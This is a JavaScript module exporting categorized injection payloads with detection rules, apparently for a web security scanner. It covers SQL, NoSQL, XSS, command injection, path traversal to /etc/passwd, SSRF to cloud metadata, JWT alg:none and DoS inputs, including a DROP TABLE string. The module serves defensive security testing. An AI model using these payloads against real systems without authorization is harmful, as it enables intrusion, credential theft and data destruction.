'use strict';

// ============================================================================
// ATTACK PAYLOADS
// ============================================================================
// Organized by vulnerability class. Each payload has a value to inject and
// detection patterns to check in the response.
// ============================================================================

const PAYLOAD_CATEGORIES = {
    // ── NoSQL Injection ─────────────────────────────────────────────
    nosql: {
        name: 'NoSQL Injection',
        cwe: 'CWE-943',
        severity: 'HIGH',
        payloads: [
            { value: { $gt: '' }, detect: 'data_returned', label: '$gt operator injection' },
            { value: { $ne: null }, detect: 'data_returned', label: '$ne null bypass' },
            { value: { $regex: '.*' }, detect: 'data_returned', label: '$regex wildcard' },
            { value: { $where: 'return true' }, detect: 'data_returned', label: '$where JS injection' },
            { value: { $exists: true }, detect: 'data_returned', label: '$exists enumeration' },
        ],
    },

    // ── XSS (Reflected) ────────────────────────────────────────────
    xss: {
        name: 'Cross-Site Scripting',
        cwe: 'CWE-79',
        severity: 'HIGH',
        payloads: [
            { value: '<script>alert(1)</script>', detect: 'reflected', label: 'Basic script tag' },
            { value: '"><img src=x onerror=alert(1)>', detect: 'reflected', label: 'IMG onerror' },
            { value: "';alert(1)//", detect: 'reflected', label: 'Quote break + alert' },
            { value: '<svg onload=alert(1)>', detect: 'reflected', label: 'SVG onload' },
            { value: '{{constructor.constructor("return this")()}', detect: 'reflected', label: 'Template injection' },
        ],
    },

    // ── SQL Injection ───────────────────────────────────────────────
    sql: {
        name: 'SQL Injection',
        cwe: 'CWE-89',
        severity: 'CRITICAL',
        payloads: [
            { value: "' OR '1'='1", detect: 'error_or_data', label: 'Classic OR bypass' },
            { value: "'; DROP TABLE users; --", detect: 'error_message', label: 'DROP TABLE' },
            { value: "' UNION SELECT NULL,NULL--", detect: 'error_or_data', label: 'UNION SELECT' },
            { value: "1; WAITFOR DELAY '0:0:5'--", detect: 'timing', label: 'Time-based blind (MSSQL)' },
            { value: "1' AND SLEEP(5)--", detect: 'timing', label: 'Time-based blind (MySQL)' },
        ],
    },

    // ── Command Injection ───────────────────────────────────────────
    command: {
        name: 'OS Command Injection',
        cwe: 'CWE-78',
        severity: 'CRITICAL',
        payloads: [
            { value: '; echo CMDINJTEST', detect: 'canary', canary: 'CMDINJTEST', label: 'Semicolon break' },
            { value: '| echo CMDINJTEST', detect: 'canary', canary: 'CMDINJTEST', label: 'Pipe break' },
            { value: '`echo CMDINJTEST`', detect: 'canary', canary: 'CMDINJTEST', label: 'Backtick subshell' },
            { value: '$(echo CMDINJTEST)', detect: 'canary', canary: 'CMDINJTEST', label: 'Dollar subshell' },
            // Safe timing test — no destructive commands
            { value: '; sleep 3', detect: 'timing', label: 'Sleep timing' },
        ],
    },

    // ── Path Traversal ──────────────────────────────────────────────
    path_traversal: {
        name: 'Path Traversal',
        cwe: 'CWE-22',
        severity: 'HIGH',
        payloads: [
            { value: '../../../etc/passwd', detect: 'canary', canary: 'root:', label: 'Unix /etc/passwd' },
            { value: '..\\..\\..\\windows\\win.ini', detect: 'canary', canary: '[extensions]', label: 'Windows win.ini' },
            { value: '....//....//....//etc/passwd', detect: 'canary', canary: 'root:', label: 'Double-dot bypass' },
            { value: '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd', detect: 'canary', canary: 'root:', label: 'URL-encoded' },
            { value: '/etc/passwd', detect: 'canary', canary: 'root:', label: 'Absolute path' },
        ],
    },

    // ── SSRF ────────────────────────────────────────────────────────
    ssrf: {
        name: 'Server-Side Request Forgery',
        cwe: 'CWE-918',
        severity: 'HIGH',
        payloads: [
            { value: 'http://169.254.169.254/latest/meta-data/', detect: 'canary', canary: 'ami-id', label: 'AWS metadata' },
            { value: 'http://127.0.0.1:22', detect: 'status_change', label: 'Localhost port scan' },
            { value: 'http://[::1]/', detect: 'status_change', label: 'IPv6 localhost' },
            { value: 'http://0x7f000001/', detect: 'status_change', label: 'Hex IP bypass' },
        ],
    },

    // ── Header Injection / CRLF ─────────────────────────────────────
    header_injection: {
        name: 'Header Injection',
        cwe: 'CWE-113',
        severity: 'MEDIUM',
        payloads: [
            { value: 'test\r\nX-Injected: true', detect: 'header', header: 'x-injected', label: 'CRLF injection' },
            { value: 'test%0d%0aX-Injected:%20true', detect: 'header', header: 'x-injected', label: 'URL-encoded CRLF' },
        ],
    },

    // ── Prototype Pollution ─────────────────────────────────────────
    prototype_pollution: {
        name: 'Prototype Pollution',
        cwe: 'CWE-1321',
        severity: 'HIGH',
        payloads: [
            { value: { '__proto__': { 'polluted': true } }, detect: 'no_error', label: '__proto__ injection' },
            { value: { 'constructor': { 'prototype': { 'polluted': true } } }, detect: 'no_error', label: 'constructor.prototype' },
        ],
    },

    // ── Auth Bypass ─────────────────────────────────────────────────
    auth_bypass: {
        name: 'Authentication Bypass',
        cwe: 'CWE-287',
        severity: 'CRITICAL',
        payloads: [
            { value: null, detect: 'no_auth_check', label: 'No token (expect 401/403)' },
            { value: 'invalid-token', detect: 'no_auth_check', label: 'Invalid JWT (expect 401/403)' },
            { value: 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4ifQ.', detect: 'no_auth_check', label: 'JWT alg:none bypass' },
        ],
    },

    // ── Oversized Input ─────────────────────────────────────────────
    overflow: {
        name: 'Input Overflow',
        cwe: 'CWE-400',
        severity: 'MEDIUM',
        payloads: [
            { value: 'A'.repeat(10000), detect: 'error_500', label: '10KB string' },
            { value: 'A'.repeat(1000000), detect: 'error_500', label: '1MB string' },
            { value: Array(1000).fill({ a: 'b' }), detect: 'error_500', label: 'Large array (1000 objects)' },
        ],
    },

    // ── ReDoS ───────────────────────────────────────────────────────
    redos: {
        name: 'Regular Expression DoS',
        cwe: 'CWE-1333',
        severity: 'HIGH',
        payloads: [
            { value: 'a'.repeat(30) + '!', detect: 'timing', label: 'Exponential backtrack (a+)+' },
            { value: '(' + '('.repeat(50) + ')', detect: 'timing', label: 'Nested groups' },
            { value: 'aaaa'.repeat(10) + 'b', detect: 'timing', label: 'Polynomial backtrack' },
        ],
    },
};

module.exports = { PAYLOAD_CATEGORIES };
